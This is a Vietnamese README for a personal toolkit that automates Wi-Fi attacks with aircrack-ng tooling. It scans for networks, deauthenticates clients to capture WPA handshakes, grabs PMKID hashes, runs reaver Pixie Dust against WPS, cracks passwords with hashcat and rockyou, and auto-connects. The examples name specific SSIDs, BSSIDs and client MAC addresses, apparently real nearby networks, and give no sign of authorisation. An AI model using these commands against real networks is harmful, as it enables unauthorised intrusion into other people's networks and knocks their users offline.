# scan-wifi — aircrack-ng theo SSID

## Một terminal (khuyến nghị)

```bash
cd ~/Projects/scan-wifi

# Capture + deauth tự động → báo khi có handshake
sudo ./capture-auto.sh C6-715

# Hoặc full: capture → crack → connect
sudo ./e2e-aircrack.sh C6-715
```

`capture-auto.sh` chạy airodump **nền**, tự deauth nhịp khi thấy client — **không cần terminal 2**.

## End-to-end

```bash
sudo ./e2e-aircrack.sh KB-NOIBO
sudo ./e2e-aircrack.sh TaiChau
sudo ./e2e-aircrack.sh TaiChau wlan0   # tùy chọn interface
```

Script tự **quét nmcli** → chọn AP cùng SSID **signal mạnh nhất** → bắt handshake → crack (wordlist nhỏ → **tự fallback rockyou**) → kết nối.

## PMKID (không cần client online)

```bash
sudo ./pmkid-capture.sh "C6-814" wlan0 90
./crack-rockyou.sh "C6-814"
```

Cần `hcxdumptool` 7.x (pacman): `sudo pacman -S hcxdumptool hcxtools`

Script dùng `-w`, BPF filter và kênh dạng `11a`/`36b` (hcxdumptool 7.x).

## WPS / Pixie Dust

```bash
sudo ./wps-scan.sh "C6-814"
# Nếu WPS bật:
sudo reaver -i wlan0mon -b 98:00:6A:38:94:91 -K 1 -vv
```

Cần `reaver` (chứa `wash`): `sudo pacman -S reaver`

## Hai terminal (thủ công)

```bash
# T1
sudo ./capture.sh C6-715

# T2 — khi thấy STATION
sudo ./deauth.sh 28:C8:7C:8A:BF:F6 wlan0mon 36:C3:56:B4:02:39
```

## Wordlist theo SSID

Đặt file `wordlists/<slug>-target.txt` — slug = SSID lowercase, ký tự đặc biệt → `-`:

- `KB-NOIBO` → `wordlists/kb-noibo-target.txt` (đã có)
- `TaiChau` → `wordlists/taichau-target.txt`

Luôn gộp thêm `wordlists/10k-most-common.txt` khi crack.

## Crack

```bash
# Tự động: wordlist nhỏ → nếu fail thì rockyou/hashcat
./crack-cap.sh C6-814

# Chỉ rockyou (hashcat) — tương đương 2 lệnh:
#   hcxpcapngtool -o captures/c6-814.hc22000 captures/c6-814-02.cap
#   hashcat -m 22000 captures/c6-814.hc22000 .../rockyou.txt
./crack-rockyou.sh C6-814
./crack-cap.sh C6-814 --rockyou
```

Cài thêm (CachyOS/Arch — **AUR**, không có trong pacman chính):

```bash
yay -S rockyou hcxtools hashcat
sudo pacman -S hcxdumptool reaver   # PMKID + WPS
# hoặc: paru -S rockyou hcxtools hashcat
```

Rockyou cài vào `/usr/share/dict/rockyou.txt`

## SSID có dấu cách (vd. `C6-814 5G`)

**Luôn bọc trong dấu ngoặc kép:**

```bash
sudo ./capture-auto.sh "C6-814 5G" 45
sudo ./e2e-aircrack.sh "C6-814 5G"
./crack-cap.sh "C6-814 5G"
./connect-wifi.sh "C6-814 5G" 111111111 98:00:6A:38:94:92
```

File lưu theo slug: `C6-814 5G` → `captures/c6-814-5g-01.cap` · wordlist `wordlists/c6-814-5g-target.txt`

**Lưu ý:** `C6-814` và `C6-814 5G` là **2 mạng khác** (BSSID/kênh/pass khác nhau).

File lưu tại `captures/<slug>-01.cap`, ví dụ:

- `captures/kb-noibo-01.cap`
- `captures/taichau-01.cap`

## Scripts

| Script | Mô tả |
|--------|--------|
| `capture-auto.sh` | Capture + deauth, chờ handshake |
| `e2e-aircrack.sh` | Capture → crack → connect |
| `pmkid-capture.sh` | Bắt PMKID (không cần client) |
| `wps-scan.sh` | Quét WPS + hướng dẫn Pixie Dust |
| `crack-cap.sh` / `crack-rockyou.sh` | Crack offline |
| `connect-wifi.sh` | Kết nối sau khi có pass |
| `alt-vectors.sh` | Hướng dẫn khi handshake fail |

Capture/log lưu trong `captures/` (gitignore — không commit).
